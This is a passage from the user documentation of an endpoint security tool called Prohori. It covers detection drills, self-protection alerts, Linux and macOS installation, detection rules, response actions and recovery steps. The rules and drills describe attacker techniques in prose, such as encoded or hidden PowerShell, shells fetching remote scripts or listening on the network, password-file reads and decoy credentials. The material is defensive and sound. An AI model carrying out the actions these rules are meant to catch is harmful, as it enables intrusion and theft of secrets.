- **Devices** (from 1.12): a stick, keyboard or other device that was plugged in up to 2 minutes before the story began, or during it, is listed. It names no
  program, so it may be chance; its name is what it calls itself.
- **An alert that names neither a process nor such a file** stays alone, for example one about the router.
- **The latest 50 stories are kept,** with up to 100 alerts each and 40 things of a kind listed; more are counted. They stand in the
  audit log, on this PC only.

**To keep or to show:** `prohori story show story-1 -f html -o story.html` writes the story as one page without scripts or outside
content, `-f pdf` as a PDF (step 74c, ADR-0141); [an example](examples/story.html). Account names and the passwords and keys Prohori recognises are replaced; the rest is as
it was, so read it before you share it. `--summary` adds a paragraph by a language model on this PC. A story is never sent to a model
elsewhere.

**Several signs together** (step 74b, ADR-0140): when alerts of three different kinds belong to one story, PRH-STORY-001 (critical)
says so once. Kinds are, for example: an unusual start, something that starts by itself, weakened protection, deeper rights, an attack
on files, spying, taking orders. Low alerts do not count, and two rules that see the same act are one kind. So you can leave the single
rules on "observe" and be asked only when it is serious:

```yaml
version: 1
mode: ask
playbooks:
  - id: attack
    when: {rule: PRH-STORY-001}
    do: [suspend_process, isolate_host]
    mode: ask
    ttl: 1h
```

The program frozen is the one of the last alert, not all of the story.

## Try it yourself

`prohori drill pc` shows whether the service on your PC really sees something, and how soon (step 75a, ADR-0142). It does three harmless
things, waits for the alert of each, and takes everything away again:

| Drill | What it does | Rule | Limit |
| ----- | ------------ | ---- | ----: |
| `encoded` | PowerShell gets an encoded command that prints one line | PRH-PROC-001 | 5 s |
| `hidden` | The same without a window | PRH-EXEC-006 | 5 s |
| `microphone` | A note that an unknown program used the microphone, for a file that is no program | PRH-SPY-003 | 20 s |

It needs no administrator and no network, and touches none of your files. What your policy says is done as for a real alert; a frozen
drill is ended by the command itself. Your antivirus may react to the first two, since malware starts PowerShell in the same way.

On Linux the three are others:

| Drill | What it does | Rule | Limit |
| ----- | ------------ | ---- | ----: |
| `fetched` | A shell waits; its command line names a script fetched from the internet | PRH-LNX-002 | 5 s |
| `connected` | A shell waits; its command line names another computer | PRH-LNX-003 | 5 s |
| `memory` | A copy of `sleep` starts from shared memory | PRH-LNX-004 | 5 s |

- **It proves the way from the sensor to the alert,** not that a real attack is caught.
- **What you see besides:** the alerts and one or more [stories](#one-story) stay in the audit log.

## Attacks on Prohori itself

Whoever wants to work in peace switches the security program off first (S2.7). Normal programs cannot: the service, its files, its
policy and its log belong to the administrators. Malware with administrator rights can, and Prohori cannot prevent that. It tells
(step 75c, ADR-0144):

| What somebody does | What you see |
| ------------------ | ------------ |
| Ends the service's process | Windows starts it again; PRH-SELF-005 (high) at that start. After a power cut there is no alert |
| Floods the PC with events to hide one | PRH-SELF-002 (high) when events were missed |
| Stops Sysmon or switches a log off | PRH-SELF-003 (high) after 30 seconds |
| Lets more through in the policy | PRH-SELF-004 (medium) with the changes, when the service reads the policy |
| Changes the audit log | PRH-WIN-010 (high) in the daily check; `prohori audit verify` at any time |

- **Not told:** stopping or uninstalling the service in the ordinary way, as you would yourself. `prohori service status` shows that it
  does not run, and the audit log holds the stop.
- **Not covered:** somebody who changes the service's program as an administrator, or who controls Windows' core.

## Linux

> New in v1.8.0 and tried on GitHub's Ubuntu machines only. Needs systemd and, to block addresses, nftables.

**Install it.** The service runs as root, so its code has to belong to root. Make an environment for it alone:

```bash
sudo python3 -m venv /opt/prohori
sudo /opt/prohori/bin/pip install "prohori[endpoint]"
sudo /opt/prohori/bin/prohori service install
/opt/prohori/bin/prohori service status
```

It only reports (observe mode) until you write a policy. Prohori refuses to install from an environment that a user can change.

- **The policy** is `/var/lib/prohori/policy.yml`. After a change: `sudo /opt/prohori/bin/prohori policy reload`.
- **Who may ask:** you, for the status and the actions; root, for everything. Commands that change something need `sudo` and the full path, such as
  `sudo /opt/prohori/bin/prohori respond undo act-42`.
- **Update it:** `sudo /opt/prohori/bin/pip install --upgrade "prohori[endpoint]"`, then `sudo systemctl restart prohori`.
- **Remove it:** `sudo /opt/prohori/bin/prohori service uninstall`. It first lets go of what it holds. The data stay unless you add `--remove-data`.
- **Its messages:** `journalctl -u prohori`.

### What starts by itself on Linux

> New in v1.11.0 (step 91a, ADR-0179). Tried on made-up trees of files and, reading only, on an Ubuntu; not yet with real entries on a real Linux PC.

The service looks a few minutes after its start and then every half hour. The first look is the baseline; after that it tells what is new **and odd**. Everything new is listed.

| Where | What is told |
| ----- | ------------ |
| Units and timers of systemd that came with no package, also those of each user, and additions to units of packages | the program lies in `/tmp`, `/var/tmp` or `/dev/shm`; the command hides, or fetches and runs; root runs a file that others may change |
| Every line of every cron table, scripts in `cron.daily` and the like, `rc.local`, scripts at sign-in or at a network change | the same |
| Start-up files of shells, for everybody and of each user | only lines that look like an attack. Your other lines are not listed: they are nobody's business |
| `/etc/ld.so.preload` | every line: such a library is loaded into every program |
| `authorized_keys` of each user | every new key (PRH-LNX-010), with its comment and a short mark, never the whole key in the alert |
| Accounts of people that can sign in | every new one (PRH-LNX-011); those with a number below 1000, as packages make them, are not told, but their keys are read |
| Who may become root (`sudo`, `wheel`, `docker`, `lxd`, `disk`, number 0) | every new one (PRH-WIN-023) |

```bash
prohori startup list --new --odd
sudo /opt/prohori/bin/prohori startup disable st-1a2b3c4d
sudo /opt/prohori/bin/prohori startup restore act-42
```

- **Switched off exactly:** one line is taken out of its file, which keeps its owner and rights; a unit is disabled; another file is moved to Prohori's own folder. `restore` puts back the same.
- **Never switched off:** what came with a package, and units that protect the PC or that it cannot do without. An attacker's line in a file of a package can be taken out.
- **Packages** are known from the lists of `dpkg` or from `rpm`. Without either, every unit in `/etc` counts as added, and nothing in `/usr/lib` is looked at.
- **Files in home folders** are opened without following links. A home that is locked, or a file that could not be read, is not compared, so nothing in it looks new later.
- **Not seen:** what came and went between two looks, `at` jobs, new libraries of the sign-in (`pam.d` is read for odd lines only), modules of the kernel, and entries that look ordinary: a unit with an innocent name
  that starts a program in `/opt` is listed, not told.

### Decoys and the ransomware shield on Linux

> New in v1.11.0 (step 91b, ADR-0180). Needs Linux 5.17 or later.

The kernel itself (`fanotify`) tells the service which program changed, renamed or deleted a document. The service listens in the folders Desktop, Documents, Pictures, Music, Videos,
Downloads, Templates and Public of everybody who can sign in, whatever your desktop calls them, and in the folders below. It hears the names of documents, pictures, music and archives only, and reads none of them.

- **`prohori decoys place`** works as [on Windows](#ransomware): three small files that nobody has a reason to touch, and false passwords and keys. File managers do not show them, because their names go into the
  folder's `.hidden` list. A program that changes one is PRH-RANSOM-002; one that opens the false passwords is PRH-SPY-005. No administrator is asked; taking them away is no alarm.
- **Documents made unreadable** (PRH-RANSOM-005): a program that deletes, writes over or renames 12 documents within a minute has the newest files there looked at. On Linux this includes writing over a file in place,
  and the alert names the program, so a playbook can freeze it.
- **Many deleted documents** (PRH-RANSOM-003) in `/home`. What your file manager deletes is left out.
- **The level `protect`** of the [ready-made policies](#ready-made-policies) freezes the program.

`prohori service status` shows under `documents` whether the kernel tells, and why not.

- **Not watched:** folders you made beside those above, hidden folders, `node_modules` and the like, and more than 20,000 folders in all. A new folder is watched after a second, so what happens in its first second is missed.
- **Not on every disk:** some file systems, such as network folders and some encrypted homes, do not tell who changes files. The status says so.
- **Some files are lost** before a program is frozen, as on Windows. There are no shadow copies on Linux; `prohori vault` has been tried on Windows only. Keep a backup that is not connected.
- **A program that ran as root** could stop the service first. That is told (PRH-SELF-005), not prevented.

### Who connects to whom on Linux

> New in v1.11.0 (step 92a, ADR-0182).

The kernel's own trace tells the service which program begins a TCP connection, and to whom. Nothing is loaded into the kernel. `systemd-resolved` (version 252 or later) tells which names were looked up; a name is given to the
program that then connects to one of its addresses. The same rules as on Windows read both:

| Rule | What it notices |
| ---- | --------------- |
| PRH-SPREAD-001, PRH-SPREAD-002 | One program connects to several computers of your network, or to many ports of one |
| PRH-SPREAD-008 | Very many connections to a service of this PC |
| PRH-C2-001 | A program nobody vouches for reports at regular times |
| PRH-C2-002, PRH-C2-007 | The name of a mining pool, or many names a machine made up |
| PRH-C2-004 | A flood of connections to one address |
| PRH-C2-005, PRH-C2-006 | An address or name on the lists you downloaded with `prohori intel update` |
| PRH-NET-004 | A shell, or a program nobody vouches for, begins to wait for calls from the network |

**Who vouches.** Programs of Linux carry no signature. A program in `/usr`, `/opt`, `/snap` and the like was put there by root and counts as vouched for; one in a home folder, `/tmp`, `/var/tmp`, `/dev/shm` or `/var/www` does not. Python,
Node.js, Go, Java and similar tools in a home folder do count, since developers install them there and they are busy all day; malware that calls itself `node` in your home folder is missed by these rules.

- **Not seen:** UDP, and with it HTTP/3; programs that ask a name server of their own, as some browsers do; connections inside the PC. A name that does not exist is not tied to a program, so PRH-C2-003 does not work on Linux.
- **Not in WSL and containers:** programs have other numbers there than the kernel knows. The service tries it out when it starts, and says so instead of naming the wrong program.
- `prohori service status` shows both under `connections` and `names`.

### The checkup on Linux and macOS

`prohori checkup` also reads a Linux PC and a Mac (ADR-0150): which protections are on, what each is for and what to do. It only reads, and
makes no change on these systems. The service on Linux runs it every day and alerts when a protection was switched off. What the service does on a Mac is [below](#macos).

```bash
prohori checkup              # on Linux, as you: some checks can be read by root only
sudo /opt/prohori/bin/prohori checkup --local
```

On Linux it checks:

| Check | ID | Risk when not right |
| ----- | -- | ------------------- |
| Firewall | `linux-firewall` | high |
| Limits for programs (AppArmor or SELinux) | `linux-access-control` | medium |
| Secure Boot | `linux-secure-boot` | medium |
| Disk encryption | `linux-disk-encryption` | medium |
| Random memory layout | `linux-memory-layout` | high |
| Programs cannot read each other's memory | `linux-process-memory` | medium |
| Protection against tricks with links | `linux-links` | medium |
| Holes in the processor | `linux-processor` | low |
| Automatic security updates | `linux-automatic-updates` | medium |
| Last look for updates | `linux-updates` | high |
| Updates that wait for a restart | `linux-restart` | medium |
| Accounts without a password | `linux-empty-passwords` | high |
| A second root account | `linux-second-root` | high |
| sudo asks for the password | `linux-sudo` | medium |
| Rights of the account files | `linux-account-files` | high |
| Root over SSH | `linux-ssh-root` | high |
| Passwords over SSH | `linux-ssh-password` | medium |
| System log across restarts | `linux-journal` | low |

On macOS it checks:

| Check | ID | Risk when not right |
| ----- | -- | ------------------- |
| Gatekeeper | `mac-gatekeeper` | high |
| Firewall | `mac-firewall` | medium |
| System Integrity Protection | `mac-system-integrity` | high |
| Disk encryption (FileVault) | `mac-filevault` | medium |
| Password after sleep | `mac-screen-lock` | medium |
| Automatic updates | `mac-updates` | high |
| Sign-in at the start | `mac-auto-login` | high |
| Guest account | `mac-guest` | low |
| Remote login (SSH) | `mac-remote-login` | low |

- **Known on Linux:** ufw, firewalld and own rules of nftables; apt and dnf; AppArmor and SELinux. On other distributions some checks say
  "unknown", never "OK".
- **Not looked at:** the screen lock of Linux desktops, programs from other sources (Snap, Flatpak), and antivirus programs.

The response engine uses Linux' own tools (ADR-0147):

| Action | On Linux |
| ------ | -------- |
| Freeze a program, and let it go on | `SIGSTOP` and `SIGCONT` |
| Block an address, cut the PC off | a table of its own in nftables, `inet prohori` |
| Block the network for one program | a group of its own for the program (cgroup v2), whose traffic that table drops |
| Put a file aside, and back | moved without following links; the right to run is taken away and given back |
| Switch off what starts by itself | [one line of a file taken out, a unit disabled, or a file moved aside](#what-starts-by-itself-on-linux) |
| Lock the screen | `loginctl lock-sessions` |

What is read (ADR-0148), as root and without changing a setting:

- **Program starts,** from the kernel itself, with command line and parent. Programs that end within a moment are missed.
- **Sign-ins and `sudo`,** from the systemd journal. Entries that anybody could have written under a false name do not count.
- **What starts by itself, keys and accounts,** compared every half hour: see [above](#what-starts-by-itself-on-linux).
- **Changes to documents,** from the kernel: see [above](#decoys-and-the-ransomware-shield-on-linux).
- **Connections and names,** from the kernel and `systemd-resolved`: see [above](#who-connects-to-whom-on-linux).

The rules for Linux are PRH-LNX-001 to PRH-LNX-011 ([RULES.md](RULES.md)): shells started by servers or tied to a network, scripts run straight
from the internet, programs in hidden places, protection switched off, logs removed, new administrators, programs marked to run as root, the
password file read, new keys and new accounts to sign in with. The rules about sign-ins and miners work on Linux too. To freeze what the serious ones notice:

```yaml
version: 1
mode: enforce
playbooks:
  - id: linux-suspend-and-ask
    when: {rule: 'PRH-LNX-*', severity: '>=high'}
    do: [suspend_process]
    mode: enforce
```

`prohori respond list` shows what is frozen, `sudo /opt/prohori/bin/prohori respond undo ID` lets it go on. Watch the alerts for some days first. A
command that is over within a moment, such as `rm`, has done its work before it can be frozen.

Good to know:

- **Blocking one program** (new in v1.11.0, ADR-0183) covers what runs of it, what it starts, and a new start of it within a moment. Connections that were open are ended where the kernel can do that. It is
  refused for programs in which many others run, such as Python, Node.js and shells below `/usr`, and on kernels whose firewall does not know groups; freeze the program there. Everything it sends is dropped, not only what goes to one address.
- **Never touched:** `systemd`, `sshd`, the desktop and others a PC needs, if their file lies in a system folder; the kernel's own threads; files in
  system folders, keys and Git folders.
- **To take back without Prohori,** as root: `nft delete table inet prohori` removes all blocks (empty groups called `prohori-...` below `/sys/fs/cgroup` do nothing), `kill -CONT <pid>` lets a frozen
  program go on, and `record.json` beside a quarantined file says where it came from.

## macOS

> New in v1.11.0 (step 93a, ADR-0185), tried on GitHub's Macs only. Needs macOS 13 or later.

The same service runs on a Mac, started by `launchd`. It watches and tells; it can do little about what it finds.

**Install it.** The service runs as root, so its Python and its code have to belong to root. The Python of Homebrew belongs to you, and the one from python.org can be changed by every administrator, so make one for Prohori alone, with
[uv](https://docs.astral.sh/uv/):

```bash
sudo mkdir -p /opt/prohori-python
sudo env UV_PYTHON_INSTALL_DIR=/opt/prohori-python "$(command -v uv)" venv --managed-python --python 3.13 /opt/prohori
sudo "$(command -v uv)" pip install --python /opt/prohori/bin/python "prohori[endpoint]"
sudo /opt/prohori/bin/prohori service install
/opt/prohori/bin/prohori service status
```

**Allow it to watch.** macOS lets nobody but you decide this:

1. Open System Settings > Privacy & Security > Full Disk Access.
2. Click `+`, press Command+Shift+G, and enter the path that `prohori service status` names under "Endpoint Security".
3. Switch it on, then run `sudo /opt/prohori/bin/prohori service stop` and `service start`.

Without it Prohori lists the running programs every second. It then misses those that end sooner, and sees no sign-ins.

| What | How |
| ---- | --- |
| Program starts, sign-ins over SSH, `sudo`, and what Apple's own scanner finds (PRH-MAC-001) | Apple's `eslogger`, live |
| Agents and daemons of `launchd`, cron, odd lines in start-up files, SSH keys, administrators | compared every half hour; an entry is odd when its program hides, lies in a temporary folder, or carries no signature but its own |
| Programs that wait for calls from the network | looked at every 20 seconds |
| The checkup | every day, with an alert when a protection was switched off |

- **What it can do:** freeze a program and let it go on, put a file aside, take one key out of `authorized_keys`. Blocking the network, switching off agents and locking the screen are refused.
- **Not on a Mac:** decoys, connections by program, names that are looked up, messages on your screen. The rules about shells and scripts were written for Windows and Linux; many fit a Mac, none was measured there.
- **Remove it:** `sudo /opt/prohori/bin/prohori service uninstall`. The data in `/Library/Application Support/Prohori` stay unless you add `--remove-data`. Take the permission back in System Settings yourself.
- **Its messages:** `/var/log/prohori.log`.

## Recovery

The response engine acts only when your policy turns a playbook up to `ask` or `enforce`
(everything starts in `observe`). Whatever it does can be undone in three ways:
`prohori respond release --all`; the recovery script, which needs no Python; or by hand.

**The recovery script.** Get it with `prohori respond recovery-script -o prohori-recover.ps1`
(it is plain Windows PowerShell 5.1) and run it in an administrator PowerShell:

```powershell
powershell -ExecutionPolicy Bypass -File prohori-recover.ps1 -DryRun   # only look
powershell -ExecutionPolicy Bypass -File prohori-recover.ps1
powershell -ExecutionPolicy Bypass -File prohori-recover.ps1 -RestoreRegistry -RestoreFiles
```

- **Always:** removes every rule in the `Prohori` firewall group, resumes the processes Prohori
  suspended and puts back lowered priorities, each only if the process is still the same one
  (its start time matches the journal).
- **Only with a switch:** `-RestoreRegistry` puts back removed `Run` values (only where the
  value is still missing) and `-RestoreFiles` moves quarantined files back (only to a free path,
  and only if the file is unchanged). Without the switches it prints what it would restore.
  The script cannot check the audit log's signatures as Prohori does, so these writes trust the
  journal and the quarantine records: read the list first.
- Afterwards the audit log still lists the actions as in effect; undoing them again changes
  nothing.

**By hand:**

1. **Processes Prohori suspended.** Open Resource Monitor (`resmon`), find the process on the
   CPU tab (suspended ones are shown as such), right-click it and choose **Resume process**. A
   restart ends suspended processes instead of resuming them.
2. **Firewall rules.** In an administrator PowerShell, list them with
   `Get-NetFirewallRule -Group Prohori` and remove them with
   `Remove-NetFirewallRule -Group Prohori`. Network isolation and blocks also end by themselves
   when their TTL passes.
3. **Disabled start-up items.** Prohori removes a `Run` value only after exporting its key to
   `C:\ProgramData\Prohori\snapshots\<id>\run-key.reg.txt`; the value's name and data are
   there and in the audit log (`prohori audit show --kind action`). A Startup-folder item is
   quarantined like a file.
4. **Quarantined files.** They are moved, never deleted. Each one is in
   `C:\ProgramData\Prohori\quarantine\<id>\` with `record.json`, which gives its original
   path; move it back there and remove the `.quarantine` ending.

Before you install the service or turn on `enforce`, create a System Restore point.

## Limitations

- Without Sysmon Prohori sees only what Windows logs, which by default on a home PC leaves out
  network connections, DNS lookups and file changes; process starts then come from listing the
  processes once a second, which misses programs that run for less than that. The status lists
  what is missing. `prohori checkup` shows which logging settings are off, and
  `prohori checkup fix` turns them on.
- Prohori cannot install Sysmon on a PC without the built-in feature; the user installs it from
  Sysinternals.
- Events Windows itself dropped (a full log that wrapped while the service was stopped) are
  gone; Prohori says when its bookmark's record no longer exists.
- The build is not code-signed, so antivirus may warn about it; the provenance attestation is
  how to check it came from this repository's workflow.
- The live tests check that firewall rules are in Windows' active store, not that traffic is
  dropped: the firewall does not filter loopback, and the tests do not use the network.
  Isolation is checked by adding its rule disabled, since enabling it would cut the test machine
  off.
- `prohori respond undo` puts a start-up value back with its type. The recovery script restores text and numbers; a list
  of texts would come back as one text.
- Locking the screen from the service starts `rundll32 user32.dll,LockWorkStation` in the
  session of whoever is signed in at the PC's own screen; a Remote Desktop session is not
  locked, and with no one at the screen the action fails. This is tested with stand-ins, not on
  a real desktop.
- A local program allowed to connect can hold the service's few pipe connections open for up to
  five seconds each; it slows other clients down but cannot make the service act.
- `disable_persistence` does not stop a program that runs already, and leaves WMI subscriptions alone.
- Questions (`ask`) are kept in memory, so a restart of the service drops them.
- Prohori's containment reacts after an event, not before it; up-front blocking comes from the
  Windows features it turns on.
- Malware that works inside a program of Windows, or as a signed service, is told but not frozen by itself
  ([why](#the-never-touch-list)).
- An attacker with administrator rights can stop Prohori; the audit log makes that visible but
  does not prevent it.
- Run from an ordinary prompt, `prohori checkup` needs an administrator prompt to read a few
  checks. It was tested live on Windows Server (GitHub's runner, as administrator); Windows Home
  and the ordinary-prompt path are covered by unit tests only. Of the fixes, script block
  logging and firewall logging are made and undone live; the others are tested on a fake PC.
- Fixes need the service installed and running. A key Prohori created for a registry value is
  left, empty, after an undo.
